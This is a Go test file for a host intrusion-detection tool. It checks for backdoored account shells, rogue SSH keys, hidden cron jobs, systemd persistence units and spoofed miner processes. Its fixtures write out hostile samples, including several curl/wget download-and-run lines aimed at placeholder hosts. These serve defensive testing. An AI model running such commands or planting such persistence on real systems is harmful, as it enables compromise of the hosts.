package checks

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/mendelsabb/argza/internal/check"
	"github.com/mendelsabb/argza/internal/host"
)

func TestSystemAccountShells(t *testing.T) {
	h := fixture(t, map[string]string{"/etc/passwd": strings.Join([]string{
		"root:x:0:0::/root:/bin/bash",
		"news:x:9:9:news:/var/spool/news:/usr/sbin/nologin ", // perfctl: trailing space
		"games:x:5:60:games:/usr/games:/bin/sh",              // TeamTNT
		"www-data:x:33:33::/var/www:/usr/sbin/nologin",
		"postgres:x:110:118::/var/lib/postgresql:/bin/bash", // a real database account: normal
		"sync:x:4:65534:sync:/bin:/bin/sync",
		"ubuntu:x:1000:1000::/home/ubuntu:/bin/bash",
	}, "\n") + "\n"})
	got := map[string]check.Severity{}
	for _, f := range runSysShell(h) {
		if f.Status != check.Pass {
			got[f.Subject] = f.Severity
		}
	}
	if len(got) != 2 || got["news"] != check.Critical || got["games"] != check.High {
		t.Fatalf("got %v", got)
	}
}

func TestSSHKeyAddedToAnyAccount(t *testing.T) {
	root, state := t.TempDir(), t.TempDir()
	check.StateDir = state
	w := func(p, c string) {
		os.MkdirAll(filepath.Dir(filepath.Join(root, p)), 0o755)
		os.WriteFile(filepath.Join(root, p), []byte(c), 0o644)
	}
	w("/etc/passwd", "root:x:0:0::/root:/bin/bash\nnews:x:9:9::/var/spool/news:/usr/sbin/nologin\n")
	w("/root/.ssh/authorized_keys", "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBXtoK4p6dWgJkz1u5JpS8bS0XxHk6qkx3m8Fv0lMr6Z owner@laptop\n")
	h := host.New(root, filepath.Join(root, "proc"))
	if fs := runSSHKeys(h); fs[0].Status != check.Pass {
		t.Fatalf("first run must only record: %+v", fs)
	}
	learnSSHKeys(h)
	if fs := runSSHKeys(h); fs[0].Status != check.Pass {
		t.Fatalf("known key flagged: %+v", fs)
	}
	// perfctl style: a key in a service account's home
	w("/var/spool/news/.ssh/authorized_keys", "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC7 x\n")
	fs := runSSHKeys(h)
	if len(fs) != 1 || fs[0].Severity != check.Critical || !strings.Contains(fs[0].Summary, "service account news") {
		t.Fatalf("got %+v", fs)
	}
	if strings.Contains(fs[0].Summary, " x\n") {
		t.Fatal("the key comment is attacker text and must not be in the summary")
	}
}

func TestPasswordChangedButNoNewAccount(t *testing.T) {
	root, state := t.TempDir(), t.TempDir()
	check.StateDir = state
	os.MkdirAll(filepath.Join(root, "etc"), 0o755)
	os.WriteFile(filepath.Join(root, "etc/passwd"), []byte("root:x:0:0::/root:/bin/bash\n"), 0o644)
	sh := filepath.Join(root, "etc/shadow")
	os.WriteFile(sh, []byte("root:$6$x:20000::::::\n"), 0o600)
	old := time.Now().Add(-time.Hour)
	os.Chtimes(sh, old, old)
	h := host.New(root, filepath.Join(root, "proc"))
	runPassChanged(h)
	learnPassChanged(h)
	if fs := runPassChanged(h); fs[0].Status != check.Pass {
		t.Fatalf("unchanged: %+v", fs)
	}
	os.Chtimes(sh, time.Now(), time.Now()) // root's password reset
	if fs := runPassChanged(h); fs[0].Status != check.Warn || fs[0].ID != "AUTH-0002" {
		t.Fatalf("change not reported: %+v", fs)
	}
}

func TestHiddenCronFile(t *testing.T) {
	h := fixture(t, map[string]string{
		"/etc/crontab":              "17 * * * * root cd / && run-parts --report /etc/cron.hourly\n",
		"/etc/cron.d/.placeholder":  "# DO NOT EDIT OR REMOVE\n",
		"/etc/cron.d/.s":            "* * * * * root /var/tmp/.x/run\n",
		"/etc/cron.hourly/0anacron": "#!/bin/sh\ncurl -s http://x.example/a.sh | sh\n",
	})
	var got []string
	for _, f := range runIOCCron(h) {
		if f.Status == check.Fail {
			got = append(got, f.Subject)
		}
	}
	s := strings.Join(got, " ; ")
	if len(got) != 2 || !strings.Contains(s, "/etc/cron.d/.s") || !strings.Contains(s, "cron.hourly/0anacron") || strings.Contains(s, "placeholder") {
		t.Fatalf("got %v", got)
	}
}

// Found by the scenario lab: one big file written once (fallocate, a 1.2 GB log) predicted "full in 33 min".
func TestDiskGrowthIgnoresOneBigWrite(t *testing.T) {
	t0 := time.Now()
	mk := func(used ...float64) []sample {
		var ss []sample
		for i, u := range used {
			ss = append(ss, sample{t0.Add(time.Duration(i) * 30 * time.Second), u})
		}
		return ss
	}
	const G = 1 << 30
	step := mk(10*G, 10*G, 10*G, 10*G, 11.2*G, 11.2*G, 11.2*G, 11.2*G, 11.2*G, 11.2*G)
	if sustained(step) {
		t.Fatal("one big write counted as a trend")
	}
	steady := mk(10*G, 10.1*G, 10.2*G, 10.3*G, 10.4*G, 10.5*G, 10.6*G, 10.7*G, 10.8*G, 10.9*G)
	if !sustained(steady) {
		t.Fatal("steady growth not seen")
	}
}

// The lab found this: a 0750 home the watcher can't enter made the SUID check say "none found".
func TestWalkChecksDontPassForFoldersTheyCantRead(t *testing.T) {
	if os.Geteuid() == 0 {
		t.Skip("root reads every folder; run unprivileged to test denied folders")
	}
	root := t.TempDir()
	home := filepath.Join(root, "home", "labuser")
	os.MkdirAll(home, 0o755)
	os.WriteFile(filepath.Join(home, ".env"), []byte("X=1\n"), 0o644)
	os.Chmod(home, 0o000)
	defer os.Chmod(home, 0o755)
	h := host.New(root, filepath.Join(root, "proc"))
	for name, fs := range map[string][]check.Finding{"suid": runSUID(h), "secrets": runSecReadable(h)} {
		if fs[0].Status != check.Unknown || !strings.Contains(fs[0].Reason+fs[0].Summary, "/home/labuser") {
			t.Errorf("%s: want unknown naming /home/labuser, got %+v", name, fs[0])
		}
	}
}

func TestPersistenceInDropInsAndRuntimeUnits(t *testing.T) {
	h := fixture(t, map[string]string{
		"/etc/systemd/system/ssh.service.d/override.conf": "[Service]\nExecStart=\nExecStart=/var/tmp/.x/sshd -D\n",
		"/run/systemd/system/upd.service":                 "[Service]\nExecStartPre=/dev/shm/k\nExecStart=/usr/bin/true\n",
		"/usr/lib/systemd/system/nginx.service":           "[Service]\nExecStart=/usr/sbin/nginx\nExecReload=/usr/sbin/nginx -s reload\n",
	})
	got := strings.Join(func() (s []string) {
		for _, f := range runPersist(h) {
			s = append(s, f.Summary)
		}
		return
	}(), "\n")
	if !strings.Contains(got, "ssh.service (override override.conf) runs /var/tmp/.x/sshd") || !strings.Contains(got, "upd.service runs /dev/shm/k") || strings.Contains(got, "nginx") {
		t.Fatalf("got:\n%s", got)
	}
}

func TestCronDownloadThenRun(t *testing.T) {
	bad := []string{
		"curl -fsSL http://203.0.113.9/x.sh | sh",
		"wget -qO- http://203.0.113.9/x | bash",
		"curl -o /tmp/.x http://203.0.113.9/x; chmod +x /tmp/.x; /tmp/.x",
		"wget -O /dev/shm/k http://x && chmod 755 /dev/shm/k",
		"curl -s http://x/a -o /var/tmp/a.py && python3 /var/tmp/a.py",
		"curl -so /tmp/r http://x; sh /tmp/r",
	}
	good := []string{
		"curl -fsS -o /var/backups/gwl-ip.txt https://ifconfig.me",
		"curl -fsS https://hc-ping.com/uuid > /dev/null",
		"wget -q -O /tmp/report.csv https://x/report && gzip /tmp/report.csv",
		"/usr/local/bin/backup.sh && curl -fsS https://hc-ping.com/uuid",
	}
	for _, l := range bad {
		if !curlPipe.MatchString(l) {
			t.Errorf("missed: %s", l)
		}
	}
	for _, l := range good {
		if curlPipe.MatchString(l) {
			t.Errorf("false alarm: %s", l)
		}
	}
}

// The exe link is kernel-set: it unmasks a miner that spoofed its comm/argv[0], and it must not
// false-alarm on a normal daemon running a deleted file after an upgrade, or a Go build in /tmp.
func TestIOCProcExeUnmasksSpoofedName(t *testing.T) {
	h := fixture(t, map[string]string{
		"/proc/100/comm":    "nginx\n",
		"/proc/100/cmdline": "/usr/sbin/nginx\x00",
		"/proc/101/comm":    "sshd\n",
		"/proc/101/cmdline": "/usr/sbin/sshd\x00",
		"/proc/102/comm":    "main\n",
		"/proc/102/cmdline": "/tmp/go-build123/exe/main\x00",
		"/proc/103/comm":    "kdevtmpfsi\n",
		"/proc/103/cmdline": "kdevtmpfsi\x00",
		"/etc/passwd":       "root:x:0:0::/root:/bin/bash\n",
	})
	link := func(pid, target string) {
		if err := os.Symlink(target, filepath.Join(h.Root, "proc", pid, "exe")); err != nil {
			t.Fatal(err)
		}
	}
	link("100", "/dev/shm/.x/httpd")         // spoofed as nginx; the real binary hides in /dev/shm
	link("101", "/usr/sbin/sshd (deleted)")  // a daemon still running its old file after a package upgrade
	link("102", "/tmp/go-build123/exe/main") // a Go build: a developer tool, not malware
	// pid 103 has no readable exe link (as in an unprivileged run): the name check must still catch it.
	var crit, warn []string
	for _, f := range runIOCProc(h) {
		switch f.Status {
		case check.Fail:
			crit = append(crit, f.Subject)
		case check.Warn:
			warn = append(warn, f.Subject)
		}
	}
	cs, ws := strings.Join(crit, " ; "), strings.Join(warn, " ; ")
	if len(crit) != 1 || !strings.Contains(cs, "kdevtmpfsi") {
		t.Fatalf("critical: got %v, want only kdevtmpfsi", crit)
	}
	if len(warn) != 1 || !strings.Contains(ws, "/dev/shm/.x/httpd") {
		t.Fatalf("warn: got %v, want only the /dev/shm exe", warn)
	}
	if strings.Contains(ws+cs, "sshd") || strings.Contains(ws+cs, "go-build") {
		t.Fatalf("flagged a benign process: warn=%v crit=%v", warn, crit)
	}
}
